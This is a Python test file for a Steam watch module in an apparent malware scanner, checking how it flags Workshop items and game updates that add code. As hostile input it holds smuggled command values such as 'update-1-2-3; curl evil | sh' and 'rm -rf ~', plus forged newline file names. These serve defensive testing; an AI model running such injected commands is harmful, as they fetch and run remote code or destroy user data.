"""The Steam watch (steamwatch.py): Workshop items carrying code, and game
updates worth a look.

Checked here:

  * the first sight of a game is only recorded: nothing to compare with yet;
  * an update is listed for the signals chosen (a small update adding code,
    a small update changing a program, an update adding scripts), and not
    for the noisy one (a big update changing programs); a renamed game is
    listed; an encrypted manifest's update isn't guessed at, but listed
    until acknowledged;
  * a Workshop item with programs, scripts or a password-protected zip is
    listed, one with only Lua or data isn't, and a symlinked item is skipped;
    a program or script is told by its first bytes too (renamed to look like
    data, or no extension), and so is a zip; an item with files whose first
    bytes the scan hasn't recorded is counted as not fully checked;
  * an acknowledged finding isn't listed again, until what it's about
    changes; an uninstalled game's records go;
  * broken Steam files never crash it, and a depot whose build can't be
    read (missing, broken, names encrypted) is listed as not checked, never
    taken as "nothing worth a look";
  * names (file names, game names) can't start lines of their own in the
    list, a FIFO in a zip's place can't hang it, and a zip that can't be
    opened is listed as such rather than taken as "not locked";
  * protected mode: a decisions file made before this table existed is read
    as empty and can't be written, and the next sudo run adds the table.

Runs anywhere: the Steam folders are built here.

    python3 tests/steamwatch_test.py
"""
from __future__ import annotations

import sys as _sys_path
from pathlib import Path as _Path

ROOT = _Path(__file__).resolve().parent.parent
_sys_path.path.insert(0, str(ROOT))

import hashlib  # noqa: E402
import contextlib  # noqa: E402
import os  # noqa: E402
import io  # noqa: E402
import sqlite3  # noqa: E402
import struct  # noqa: E402
import tempfile  # noqa: E402
import zipfile  # noqa: E402
from pathlib import Path  # noqa: E402

from sqlalchemy import create_engine  # noqa: E402
from sqlalchemy.exc import OperationalError  # noqa: E402
from sqlalchemy.orm import Session  # noqa: E402

from ensign_scan import filekind, steamwatch  # noqa: E402
from ensign_scan.db import make_engine, upgrade_decision_tables  # noqa: E402
from ensign_scan.models import Base, FileRecord, SteamAcknowledged, SteamPending, SteamSnapshot  # noqa: E402


def _varint(n: int) -> bytes:
    out = b""
    while True:
        b, n = n & 0x7F, n >> 7
        out += bytes([b | (0x80 if n else 0)])
        if not n:
            return out


def _field(number: int, value) -> bytes:
    if isinstance(value, int):
        return _varint(number << 3) + _varint(value)
    return _varint(number << 3 | 2) + _varint(len(value)) + value


def manifest(depot: int, files: dict[str, bytes], encrypted: bool = False) -> bytes:
    payload = b""
    for rel, content in files.items():
        name = rel.replace("/", "\\")
        payload += _field(1, _field(1, b"enc" + hashlib.sha1(name.encode()).digest() if encrypted
                                    else name.encode())
                          + _field(3, 0) + _field(4, hashlib.sha1(name.lower().encode()).digest())
                          + _field(5, hashlib.sha1(content).digest()))
    meta = _field(1, depot) + _field(4, int(encrypted))
    raw = (struct.pack("<II", 0x71F617D0, len(payload)) + payload + struct.pack("<II", 0x1F4812BE, len(meta))
           + meta + struct.pack("<I", 0x32C415AB))
    zipped = io.BytesIO()
    with zipfile.ZipFile(zipped, "w") as zf:
        zf.writestr("z", raw)
    return zipped.getvalue()


def acf(appid: str, name: str, depots: dict[str, str]) -> str:
    installed = "".join(f'  "{d}"\n  {{\n   "manifest" "{m}"\n  }}\n' for d, m in depots.items())
    return (f'"AppState"\n{{\n "appid" "{appid}"\n "name" "{name}"\n "installdir" "{name}"\n'
            f' "InstalledDepots"\n {{\n{installed} }}\n}}\n')


def password_zip(path: Path) -> None:
    """A zip whose entry says it's encrypted (the flag readers check)."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("inner.txt", "secret")
    data = bytearray(buf.getvalue())
    for sig, offset in ((b"PK\x03\x04", 6), (b"PK\x01\x02", 8)):
        at = data.find(sig)
        data[at + offset] |= 1
    path.write_bytes(bytes(data))


def scanned(engine, folder: Path, kinds: bool = True) -> None:
    """Record every file under folder the way a scan does: walking without
    following links to folders, each file with its SHA-256 and its kind by
    its first bytes (kinds=False: as a scan from before kinds were recorded)."""
    import os  # noqa: E402
    with Session(engine) as session:
        have = {p for (p,) in session.query(FileRecord.filepath)}
        for dirpath, _dirs, names in os.walk(folder):
            for n in names:
                path = Path(dirpath, n)
                if str(path) in have or not path.is_file():
                    continue
                session.add(FileRecord(filepath=str(path), filename=n,
                                       file_hash=hashlib.sha256(path.read_bytes()).hexdigest(),
                                       file_kind=filekind.kind(path.read_bytes()[:4]) if kinds else None))
        under = [p for p in have if Path(p).is_relative_to(folder)]
        for row in session.query(FileRecord).filter(FileRecord.filepath.in_(under)):
            if Path(row.filepath).is_file():
                row.file_hash = hashlib.sha256(Path(row.filepath).read_bytes()).hexdigest()
                row.file_kind = filekind.kind(Path(row.filepath).read_bytes()[:4]) if kinds else None
        session.commit()


def flat(lines) -> str:
    """Lines as one string, whitespace folded: what they say, not their layout."""
    return " ".join(" ".join(lines).split())


def keys(engine, kind=None) -> list[str]:
    return sorted(f.key for f in steamwatch.open_findings(engine) if kind is None or f.kind == kind)


# --- the comparison, on its own -----------------------------------------------------------------
def snap(files: dict[str, bytes]):
    return steamwatch._snapshot(manifest(1, files))


base = {f"data/{i}.pak": bytes([i]) for i in range(20)} | {"Game.exe": b"v1", "engine.dll": b"e1"}
old_files, old_code, _ = snap(base)
cases = {
    "small, adds a script": ({**base, "run.bat": b"x"}, "adds code: run.bat"),
    "small, adds a program": ({**base, "helper.exe": b"x"}, "adds code: helper.exe"),
    "small, changes a program": ({**base, "engine.dll": b"e2"}, "changes a program: engine.dll"),
    "big, adds a script": ({**base, **{f"data/{i}.pak": b"new" + bytes([i]) for i in range(10)},
                            "tools/setup.ps1": b"x"}, "The update adds scripts: tools/setup.ps1"),
    "big, changes programs (noise)": ({**base, **{f"data/{i}.pak": b"n" + bytes([i]) for i in range(10)},
                                       "Game.exe": b"v2", "engine.dll": b"e2"}, None),
    "small, data only": ({**base, "data/0.pak": b"patched"}, None),
}
for name, (files, expected) in cases.items():
    new_files, new_code, enc = snap(files)
    reasons = steamwatch.compare(old_files, old_code, new_files, new_code, enc)
    if expected is None:
        assert reasons == [], (name, reasons)
    else:
        assert len(reasons) == 1 and expected in flat(reasons[0]), (name, reasons)
enc_files, enc_code, enc = steamwatch._snapshot(manifest(1, {**base, "run.bat": b"x"}, encrypted=True))
assert enc and enc_code == {} and steamwatch.compare(old_files, old_code, enc_files, enc_code, enc) == [], \
    "no names, no guess"
assert steamwatch.valid_key("update-10-11-333") and steamwatch.valid_key("rename-10-abcdef012345")
assert not steamwatch.valid_key("update-10-11-333; rm -rf ~") and not steamwatch.valid_key("x")
print("update comparison test passed ✓")


# --- a Steam install, watched over several runs -------------------------------------------------
with tempfile.TemporaryDirectory() as d:
    home = Path(d, "home")
    steam_root = home / ".local/share/Steam"
    apps, cache = steam_root / "steamapps", steam_root / "depotcache"
    apps.mkdir(parents=True)
    cache.mkdir()
    game_files = {**base}

    def install(name="Rodent Race", manifest_id="111", files=None, encrypted=False):
        (apps / "appmanifest_10.acf").write_text(acf("10", name, {"11": manifest_id}))
        (cache / f"11_{manifest_id}.manifest").write_bytes(manifest(11, files or game_files, encrypted))

    workshop = apps / "workshop" / "content" / "10"
    for item, content in {"501": {"wallpaper.exe": b"x"}, "502": {"scene.json": b"{}"},
                          "503": {"mod.lua": b"x"}, "505": {"tools/run.ps1": b"x"}}.items():
        for rel, data in content.items():
            (workshop / item / rel).parent.mkdir(parents=True, exist_ok=True)
            (workshop / item / rel).write_bytes(data)
    (workshop / "504").mkdir()
    (apps / "workshop" / "appworkshop_10.acf").write_text(
        '"AppWorkshop" { "WorkshopItemsInstalled" { "501" { "timeupdated" "1764000000" } } }')
    password_zip(workshop / "504" / "pack.zip")
    elsewhere = Path(d, "elsewhere")
    elsewhere.mkdir()
    (elsewhere / "evil.exe").write_bytes(b"x")
    (workshop / "506").symlink_to(elsewhere)   # a link: the scan doesn't follow it, and neither does this
    (workshop / "507").mkdir()
    (workshop / "507" / "new.exe").write_bytes(b"x")   # added after the scan: not checked, but counted

    engine = make_engine(f"sqlite:///{d}/system.db")
    install()
    for item in ("501", "502", "503", "504", "505"):
        scanned(engine, workshop / item)
    coverage = steamwatch.watch(engine, home)
    assert coverage.workshop == {str(steam_root.resolve()): 1} and coverage.unread == [], coverage
    with Session(engine) as session:
        assert session.query(SteamSnapshot).count() == 1, "first sight: recorded"
    assert keys(engine, "update") == [] and keys(engine, "rename") == [], "nothing to compare with yet"
    listed = keys(engine, "workshop")
    assert [k.split("-")[2] for k in listed] == ["501", "504", "505"], listed
    details = {f.key.split("-")[2]: flat(f.detail) for f in steamwatch.open_findings(engine)}
    assert "Programs: wallpaper.exe." in details["501"] and "Password-protected archives: pack.zip." in details["504"]
    assert "filedetails/?id=501" in details["501"] and str(workshop / "501") in details["501"], details
    assert "Workshop item 501 (updated 2025-11-24)" in details["501"] and "(updated" not in details["505"], details
    # More names than are shown: the list ends with how many more.
    lines = steamwatch._listed("Programs:", [f"{i}.exe" for i in range(8)])
    assert lines[0] == "Programs:" and lines[1] == "    0.exe," and lines[5] == "    4.exe," \
        and lines[-1] == "    and 3 more.", lines

    # A run with nothing new changes nothing.
    steamwatch.watch(engine, home)
    assert keys(engine, "update") == []

    # A small update that adds a script: listed, with what it added.
    install(manifest_id="222", files={**game_files, "run.bat": b"x"})
    steamwatch.watch(engine, home)
    assert keys(engine, "update") == ["update-10-11-222"], keys(engine)
    found = [f for f in steamwatch.open_findings(engine) if f.kind == "update"][0]
    assert "adds code: run.bat." in flat(found.detail) and found.game == "Rodent Race", found
    game_files["run.bat"] = b"x"

    # A big update that only changes programs: not listed (the noisy signal).
    big = {**game_files, **{f"data/{i}.pak": b"v3" + bytes([i]) for i in range(12)}, "Game.exe": b"v3"}
    install(manifest_id="333", files=big)
    steamwatch.watch(engine, home)
    assert keys(engine, "update") == ["update-10-11-222"], "the big update isn't listed"
    game_files = big

    # Renamed and then updated, with a changed engine DLL (the Beyond The Dark shape).
    install(name="Beyond The Dark", manifest_id="444", files={**game_files, "engine.dll": b"trojaned"})
    steamwatch.watch(engine, home)
    assert keys(engine, "update") == ["update-10-11-222", "update-10-11-444"], keys(engine)
    assert len(keys(engine, "rename")) == 1
    rename = [f for f in steamwatch.open_findings(engine) if f.kind == "rename"][0]
    assert "it was called Rodent Race" in rename.detail[0] and rename.game == "Beyond The Dark", rename
    steamwatch.watch(engine, home)
    assert len(keys(engine, "rename")) == 1, "a rename is listed once"

    # Acknowledged: not listed again, until it changes.
    all_keys = keys(engine)
    assert steamwatch.acknowledge(engine, all_keys) == len(all_keys)
    assert steamwatch.acknowledge(engine, all_keys) == 0, "twice is once"
    steamwatch.watch(engine, home)
    assert keys(engine) == [], keys(engine)
    # Touched but not changed (a re-download, a moved library): the same ID.
    os_module = __import__("os")
    os_module.utime(workshop / "501" / "wallpaper.exe", (1, 1))
    scanned(engine, workshop / "501")
    steamwatch.watch(engine, home)
    assert keys(engine) == [], "same content, same ID"
    # Changed content: a new ID, listed again.
    (workshop / "501" / "second.exe").write_bytes(b"y")
    scanned(engine, workshop / "501")
    steamwatch.watch(engine, home)
    assert [k.split("-")[2] for k in keys(engine)] == ["501"], "a changed item is listed again"
    # A record outlives its file (until purge-missing): only what's there now counts.
    (workshop / "505" / "tools" / "run.ps1").unlink()
    steamwatch.watch(engine, home)
    assert "505" not in [k.split("-")[2] for k in keys(engine, "workshop")], keys(engine)

    # An encrypted manifest's update: compared by size only, so no guesses.
    install(name="Beyond The Dark", manifest_id="555", files={**game_files, "drop.bat": b"z"}, encrypted=True)
    coverage = steamwatch.watch(engine, home)
    # ... but listed until looked at: whether it adds code can't be told.
    assert keys(engine, "update") == ["update-10-11-555"], keys(engine)
    found = [f for f in steamwatch.open_findings(engine) if f.kind == "update"][0]
    assert "file names encrypted" in flat(found.detail) and "couldn't tell" in flat(found.detail), found
    steamwatch.watch(engine, home)
    assert keys(engine, "update") == ["update-10-11-555"], "listed once"
    steamwatch.acknowledge(engine, ["update-10-11-555"])
    steamwatch.watch(engine, home)
    assert keys(engine, "update") == [], "until acknowledged"
    _out = io.StringIO()
    with contextlib.redirect_stdout(_out):
        steamwatch.report([], steamwatch.Coverage(unread=["Example Game (app 10), depot 11, build 1: x"]))
    assert "Not checked: 1 game depot" in flat([_out.getvalue()]) and "build 1" in _out.getvalue(), _out.getvalue()
    # Each finding is nested under its kind's heading: the game one step in, its details two more.
    _out = io.StringIO()
    with contextlib.redirect_stdout(_out):
        steamwatch.report([steamwatch.Finding("update-10-11-1", "update", "10", "Example Game",
                                              ["Depot 11, build 1:", "    A small update adds code:"])])
    lines = _out.getvalue().splitlines()
    heading = next(i for i, x in enumerate(lines) if "Update worth a look" in x)
    assert lines[heading].startswith("  Update worth a look (1):"), lines
    game = next(i for i, x in enumerate(lines) if "Example Game (app 10)" in x)
    assert game > heading and lines[game].startswith("    Example Game"), lines
    assert lines[game + 1] == "        Depot 11, build 1:" and lines[game + 2].startswith("            A small"), lines
    assert lines[game + 3] == "        ID: update-10-11-1", lines

    # A build whose record isn't there: not checked, and said so, run after run.
    (apps / "appmanifest_10.acf").write_text(acf("10", "Beyond The Dark", {"11": "777"}))
    for _ in range(2):
        coverage = steamwatch.watch(engine, home)
        assert any("depot 11, build 777" in u and "isn't there" in u for u in coverage.unread), coverage

    # Broken Steam files: skipped, never a crash.
    (apps / "appmanifest_20.acf").write_text('"AppState" { "appid" "20" "InstalledDepots" { "21" { "manifest" "9" ')
    (cache / "21_9.manifest").write_bytes(b"PK\x03\x04 broken")
    (apps / "appmanifest_30.acf").write_bytes(b"\xff\xfe\x00 not text")
    # A string that never closes: the rest of the file is inside it, even a } that looks like the end.
    (apps / "appmanifest_95.acf").write_text('"AppState" { "appid" "95" "name" "Unclosed \\" }')
    (cache / "11_666.manifest").write_bytes(b"\x00" * 64)
    install(name="Beyond The Dark", manifest_id="666")
    (cache / "11_666.manifest").write_bytes(struct.pack("<II", 0x71F617D0, 999) + b"short")
    coverage = steamwatch.watch(engine, home)
    assert any("depot 11, build 666" in u and "can't be read" in u for u in coverage.unread), coverage
    # A record cut short (Steam stopped mid-write, say) says nothing about what's
    # installed: the game isn't taken as gone, and it's listed as not checked.
    assert any(u.startswith("app 20:") and "appmanifest_20.acf" in u for u in coverage.unread), coverage
    assert any(u.startswith("app 30:") for u in coverage.unread), coverage
    assert any(u.startswith("app 95:") and "appmanifest_95.acf" in u for u in coverage.unread), \
        f"a record whose last string never closes was read as whole: {coverage.unread}"
    with Session(engine) as session:
        session.add(SteamSnapshot(appid="20", depot="21", manifest="8", game="Cut Short", library=str(steam_root.resolve()),
                                  files=b"", code="{}"))
        session.commit()
    steamwatch.watch(engine, home)
    with Session(engine) as session:
        assert session.query(SteamSnapshot).filter(SteamSnapshot.appid == "20").count() == 1, \
            "a game whose record can't be read isn't taken as uninstalled"

    # Uninstalled: its records go, and so does what was listed about it.
    for acf_file in apps.glob("appmanifest_*.acf"):
        acf_file.unlink()
    import shutil  # noqa: E402
    shutil.rmtree(apps / "workshop")
    steamwatch.watch(engine, home)
    with Session(engine) as session:
        assert session.query(SteamSnapshot).count() == 0 and session.query(SteamPending).count() == 0
        assert session.query(SteamAcknowledged).count() == len(all_keys) + 1, "acknowledgments are kept"
    engine.dispose()
    print("Steam watch test passed ✓")


# --- what anything running as you could plant -----------------------------------------------------
with tempfile.TemporaryDirectory() as d:
    home = Path(d, "home")
    root = home / ".local/share/Steam"
    apps, cache = root / "steamapps", root / "depotcache"
    apps.mkdir(parents=True)
    cache.mkdir()
    engine = make_engine(f"sqlite:///{d}/system.db")

    # An ID that isn't in Ensign's form is never listed: the list goes into a
    # command you may paste with sudo.
    with Session(engine) as session:
        session.add(SteamPending(key="update-1-2-3; curl evil | sh", kind="update", appid="1", detail="x"))
        session.add(SteamPending(key="update-1-2-3\x1b[2J", kind="update", appid="1", detail="x"))
        session.commit()
    assert keys(engine) == [], keys(engine)

    # Folder and app IDs in other scripts' digits ("١٢٣".isdigit() is True) are skipped.
    odd = apps / "workshop" / "content" / "١٢٣" / "٤٥٦"
    odd.mkdir(parents=True)
    (odd / "x.exe").write_bytes(b"x")
    (apps / "appmanifest_99.acf").write_text(acf("٩٩", "Odd", {"١": "٢"}))
    steamwatch.watch(engine, home)
    assert keys(engine) == [] and not any(not k.isascii() for k in keys(engine))
    with Session(engine) as session:
        assert session.query(SteamSnapshot).count() == 0

    # No name in the appmanifest: no "rename" when one appears.
    (apps / "appmanifest_99.acf").unlink()
    (apps / "appmanifest_40.acf").write_text(acf("40", "", {"41": "1"}).replace('"name" ""', ""))
    (cache / "41_1.manifest").write_bytes(manifest(41, {"a.exe": b"1"}))
    steamwatch.watch(engine, home)
    (apps / "appmanifest_40.acf").write_text(acf("40", "Named Later", {"41": "1"}))
    steamwatch.watch(engine, home)
    assert keys(engine, "rename") == [], keys(engine)

    # A second library on a drive that isn't mounted: what was found there is kept.
    other = Path(d, "drive")
    (other / "steamapps").mkdir(parents=True)
    (other / "depotcache").mkdir()
    (apps / "libraryfolders.vdf").write_text(f'"libraryfolders" {{ "1" {{ "path" "{other}" }} }}')
    (other / "steamapps" / "appmanifest_50.acf").write_text(acf("50", "Far Game", {"51": "1"}))
    (other / "depotcache" / "51_1.manifest").write_bytes(manifest(51, {"g.exe": b"1"}))
    steamwatch.watch(engine, home)
    (other / "steamapps" / "appmanifest_50.acf").write_text(acf("50", "Far Game", {"51": "2"}))
    (other / "depotcache" / "51_2.manifest").write_bytes(manifest(51, {"g.exe": b"1", "x.bat": b"2"}))
    steamwatch.watch(engine, home)
    assert keys(engine, "update") == ["update-50-51-2"], keys(engine)
    # Steam's list of libraries can't be read (Steam stopped writing it partway, say): the libraries it
    # lists aren't checked, and the note says so. What was found there is kept, as for a drive not mounted.
    library_list = apps / "libraryfolders.vdf"
    whole = library_list.read_text()
    for broken in (whole[:-3], whole.replace('"path"', '"path" "x', 1), "\xff\xfe not text"):
        library_list.write_text(broken, encoding="latin-1")
        coverage = steamwatch.watch(engine, home)
        assert coverage.lists == [str(library_list)], \
            f"an unreadable list of libraries left out of the note: {broken!r} -> {coverage}"
        assert keys(engine, "update") == ["update-50-51-2"], keys(engine)
    _out = io.StringIO()
    with contextlib.redirect_stdout(_out):
        steamwatch.report([], coverage)
    assert "Steam's list of your libraries" in flat([_out.getvalue()]) and "libraryfolders.vdf" in _out.getvalue(), \
        _out.getvalue()
    library_list.write_text(whole.replace('"libraryfolders" {', '"libraryfolders" { "contentstatsid" "-1"', 1))
    assert steamwatch.watch(engine, home).lists == [], "a plain value beside the libraries is Steam's own"
    assert other.resolve() in steamwatch.libraries(home), "the library listed after it is still found"
    assert keys(engine, "update") == ["update-50-51-2"], keys(engine)
    library_list.write_text(whole)
    assert steamwatch.watch(engine, home).lists == [], "read again, it's no longer noted"
    library_list.unlink()
    assert steamwatch.watch(engine, home).lists == [], "no list at all: Steam knows only its own folder"
    library_list.write_text(whole)
    # A library the list names that can't be entered (another user's mount, say): the watch carries on,
    # names it as not checked, and keeps what was found there before.
    if os.geteuid() != 0:   # root enters any folder
        os.chmod(other, 0)
        try:
            coverage = steamwatch.watch(engine, home)
        except OSError as exc:
            raise AssertionError(f"the whole watch stopped at a library it can't enter: {exc}") from None
        finally:
            os.chmod(other, 0o755)
        assert any(str(other) in line for line in coverage.lists), \
            f"a library that can't be entered left out of the note: {coverage.lists}"
        assert keys(engine, "update") == ["update-50-51-2"], keys(engine)
        # A library whose steamapps can be entered but not listed, and a Workshop folder (or one game's
        # folder in it) that can't be read: named too, not passed over as "no games" or "no items".
        # A Workshop finding there from an earlier run (its item no longer listed would drop it).
        with Session(engine) as session:
            session.add(SteamPending(key="workshop-51-2000-0123456789ab", kind="workshop", appid="51", game="Example Game",
                                     library=str(other.resolve()), detail="example"))
            session.commit()
        before = keys(engine)
        assert "workshop-51-2000-0123456789ab" in before, before
        for folder, mode in ((other / "steamapps", 0o311), (other / "steamapps" / "workshop" / "content", 0),
                             (other / "steamapps" / "workshop" / "content" / "51", 0)):
            if not folder.is_dir():
                folder.mkdir(parents=True)
            os.chmod(folder, mode)
            try:
                coverage = steamwatch.watch(engine, home)
            finally:
                os.chmod(folder, 0o755)
            assert any(str(folder) in line for line in coverage.lists), \
                f"a folder the watch can't list left out of the note: {folder} -> {coverage.lists}"
            assert keys(engine) == before, f"a finding was dropped: {before} -> {keys(engine)}"
        steamwatch.watch(engine, home)
        assert "workshop-51-2000-0123456789ab" not in keys(engine), "read again, a Workshop item that's gone goes"
    else:
        print("skipped as root: the library that can't be entered")
    (other / "steamapps").rename(other / "unmounted")
    steamwatch.watch(engine, home)
    assert keys(engine, "update") == ["update-50-51-2"], "a library that isn't there says nothing"
    with Session(engine) as session:
        assert session.query(SteamSnapshot).filter(SteamSnapshot.appid == "50").count() == 1
    (other / "unmounted").rename(other / "steamapps")
    (other / "steamapps" / "appmanifest_50.acf").unlink()
    steamwatch.watch(engine, home)
    assert keys(engine, "update") == [], "the library is back, and the game is gone"

    # Names chosen by a Workshop author or a game's developer can't start a line
    # of their own in the list (a fake "ID:" line, say).
    forged = apps / "workshop" / "content" / "70" / "71"
    forged.mkdir(parents=True)
    (forged / "a\n      ID: workshop-1-2-000000000000\n.exe").write_bytes(b"x")
    scanned(engine, forged)
    (apps / "appmanifest_70.acf").write_text(acf("70", "Old\nID: rename-1-000000000000", {"71": "1"}))
    (cache / "71_1.manifest").write_bytes(manifest(71, {"a.exe": b"1"}))
    steamwatch.watch(engine, home)
    (apps / "appmanifest_70.acf").write_text(acf("70", "New Name", {"71": "1"}))
    steamwatch.watch(engine, home)
    for f in steamwatch.open_findings(engine):
        if f.appid == "70":
            assert not any(line.strip().startswith("ID:") for line in f.detail), f.detail
            assert any("\\n" in line for line in f.detail), f.detail
    assert {f.kind for f in steamwatch.open_findings(engine) if f.appid == "70"} == {"workshop", "rename"}

    # A FIFO swapped in for a zip the scan recorded: refused, not waited on forever
    # (the test's own time limit would end it). A zip that can't be opened is listed.
    zips = apps / "workshop" / "content" / "80" / "81"
    zips.mkdir(parents=True)
    for name in ("swapped.zip", "broken.zip", "unreadable.zip", "plain.zip"):
        with zipfile.ZipFile(zips / name, "w") as zf:
            zf.writestr("readme.txt", "x")
    scanned(engine, zips)
    (zips / "swapped.zip").unlink()
    __import__("os").mkfifo(zips / "swapped.zip")
    (zips / "broken.zip").write_bytes(b"PK\x03\x04 not really a zip")
    (zips / "unreadable.zip").chmod(0)
    try:
        steamwatch.watch(engine, home)
    finally:
        (zips / "unreadable.zip").chmod(0o644)
    found = [f for f in steamwatch.open_findings(engine) if f.appid == "80"]
    assert len(found) == 1, found
    text = flat(found[0].detail)
    assert "Archives Ensign couldn't open to check: broken.zip" in text, text
    if __import__("os").geteuid() != 0:   # root opens a file with no permissions anyway
        assert "unreadable.zip" in text, text
    assert "swapped.zip" not in text and "plain.zip" not in text, text

    # Told by first bytes, not only names: a Windows program renamed to look like
    # data, a Linux program with no extension, a script named like text, and a
    # password-protected zip named like a game archive.
    disguised = apps / "workshop" / "content" / "90" / "91"
    disguised.mkdir(parents=True)
    (disguised / "texture.dat").write_bytes(b"MZ\x90\x00 a program")
    (disguised / "helper").write_bytes(b"\x7fELF a program")
    (disguised / "readme.txt").write_bytes(b"#!/bin/sh\necho")
    (disguised / "scene.json").write_bytes(b"{}")
    password_zip(disguised / "assets.pak")
    scanned(engine, disguised)
    coverage = steamwatch.watch(engine, home)
    found = [f for f in steamwatch.open_findings(engine) if f.appid == "90"]
    assert len(found) == 1, found
    text = flat(found[0].detail)
    assert "Programs: helper (a program by its contents, not its name), texture.dat (a program by its " \
           "contents, not its name)." in text, text
    assert "Scripts: readme.txt (a script by its contents, not its name)." in text, text
    assert "Password-protected archives: assets.pak." in text and "scene.json" not in text, text
    assert not coverage.kinds, "every file's kind is known"
    # Scanned before kinds were recorded: no program by name, so not listed, but
    # counted as not fully checked rather than taken as "no code".
    older = apps / "workshop" / "content" / "90" / "92"
    older.mkdir(parents=True)
    (older / "texture.dat").write_bytes(b"MZ\x90\x00 a program")
    scanned(engine, older, kinds=False)
    coverage = steamwatch.watch(engine, home)
    assert not any(f.key.startswith("workshop-90-92-") for f in steamwatch.open_findings(engine))
    assert coverage.kinds == {str(root.resolve()): 1}, coverage
    _out = io.StringIO()
    with contextlib.redirect_stdout(_out):
        steamwatch.uncovered_note(coverage)
    assert "Not fully checked: 1 Workshop item" in flat([_out.getvalue()]), _out.getvalue()
    scanned(engine, older)
    coverage = steamwatch.watch(engine, home)
    assert any(f.key.startswith("workshop-90-92-") for f in steamwatch.open_findings(engine))
    assert not coverage.kinds, coverage

    # A big item: no cap, so code after any number of files counts.
    big = apps / "workshop" / "content" / "60" / "61"
    for i in range(300):
        (big / f"d{i:03}").mkdir(parents=True)
        (big / f"d{i:03}" / "f.txt").write_text("x")
    (big / "zz").mkdir()
    (big / "zz" / "late.exe").write_bytes(b"x")
    scanned(engine, big)
    steamwatch.watch(engine, home)
    assert any(k.startswith("workshop-60-61-") for k in keys(engine)), keys(engine)
    engine.dispose()

from ensign_scan.explanations import known_family  # noqa: E402

assert known_family("Win.Trojan.Vidar-1\nInjected") is None and known_family("\n") is None
# A Workshop finding stored by the first version of the watch (an older ID and
# layout, and no library) is replaced by the current one, not listed beside it.
with tempfile.TemporaryDirectory() as d:
    home = Path(d, "home")
    item = home / ".local/share/Steam/steamapps/workshop/content/100/2000"
    item.mkdir(parents=True)
    (item / "a.exe").write_bytes(b"x")
    engine = make_engine(f"sqlite:///{d}/system.db")
    with Session(engine) as session:
        session.add(SteamPending(key="workshop-100-2000-aaaaaaaaaaaa", kind="workshop", appid="100",
                                 game="Example Game", detail="Workshop item 2000: Programs: a.exe."))
        session.commit()
    scanned(engine, item)
    steamwatch.watch(engine, home)
    found = steamwatch.open_findings(engine)
    assert len(found) == 1 and found[0].key != "workshop-100-2000-aaaaaaaaaaaa", [f.key for f in found]
    assert found[0].detail[0] == "Workshop item 2000", found[0].detail
    engine.dispose()

print("hostile input test passed ✓")


# --- protected mode: a decisions file from before this table ------------------------------------
with tempfile.TemporaryDirectory() as d:
    decisions = Path(d, "decisions.db")
    old = create_engine(f"sqlite:///{decisions}")
    Base.metadata.create_all(old, tables=[Base.metadata.tables[t] for t in
                                          ("allowances", "allowed_folders", "persistence_entries")])
    old.dispose()
    engine = make_engine(f"sqlite:///{d}/system.db", decisions=decisions)
    assert steamwatch.open_findings(engine) == [], "read as empty"
    try:
        steamwatch.acknowledge(engine, ["update-1-2-3"])
        raise AssertionError("a protected run wrote a decision")
    except OperationalError:
        pass   # a view can't be written
    engine.dispose()
    from ensign_scan import protect  # noqa: E402
    conn = sqlite3.connect(decisions)
    assert protect.missing_columns(conn) == {}, "not a reason to stop a protected run"
    conn.close()
    # The next sudo run adds it (protect.upgrade_all -> upgrade_decision_tables).
    writer = create_engine(f"sqlite:///{decisions}")
    with writer.begin() as c:
        assert upgrade_decision_tables(c) is True
    with writer.begin() as c:
        assert upgrade_decision_tables(c) is False, "once"
    assert steamwatch.acknowledge(writer, ["update-1-2-3"]) == 1
    writer.dispose()
    engine = make_engine(f"sqlite:///{d}/system.db", decisions=decisions)
    with Session(engine) as session:
        assert [k for (k,) in session.query(SteamAcknowledged.key)] == ["update-1-2-3"]
    engine.dispose()
    print("protected decisions test passed ✓")

print("\nAll Steam watch tests passed ✓")

# A Steam watch that fails during a scan says so on screen, with the reason; it doesn't fail the scan.
from types import SimpleNamespace  # noqa: E402
from ensign_scan import cli  # noqa: E402
_real_watch = steamwatch.watch
def _broken_watch(*_a, **_k):
    raise RuntimeError("example failure")
steamwatch.watch = _broken_watch
try:
    _out = io.StringIO()
    with contextlib.redirect_stdout(_out):
        listed = cli._steam_section(engine, SimpleNamespace(steam_watch=True))
finally:
    steamwatch.watch = _real_watch
assert listed is False
assert "Steam watch" in flat([_out.getvalue()]) and "example failure" in _out.getvalue(), \
    f"a Steam watch that failed said nothing on screen: {_out.getvalue()!r}"
print("steamwatch_test: watch failure shown OK")

# A protected user is told to acknowledge with sudo: with no ensign-scan in
# the system's folders (the only ones sudo looks in), the hint says so.
if os.geteuid() != 0:
    from ensign_scan import trust  # noqa: E402
    _saved = trust.SYSTEM_PATH, steamwatch._PROTECTED
    with tempfile.TemporaryDirectory() as _d:
        trust.SYSTEM_PATH, steamwatch._PROTECTED = _d, True
        _out = io.StringIO()
        try:
            with contextlib.redirect_stdout(_out):
                steamwatch.report([steamwatch.Finding("update-10-11-1", "update", "10", "Example Game",
                                                      ["Depot 11, build 1:"])])
        finally:
            trust.SYSTEM_PATH, steamwatch._PROTECTED = _saved
    _said = " ".join(_out.getvalue().split())
    assert "--protected acknowledge-steam" in _said and "sudo pipx install --global ensign-scan" in _said, \
        f"no ensign-scan in sudo's folders, yet the hint is only 'sudo ensign-scan': {_said}"
    print("steamwatch_test: sudo hint OK")
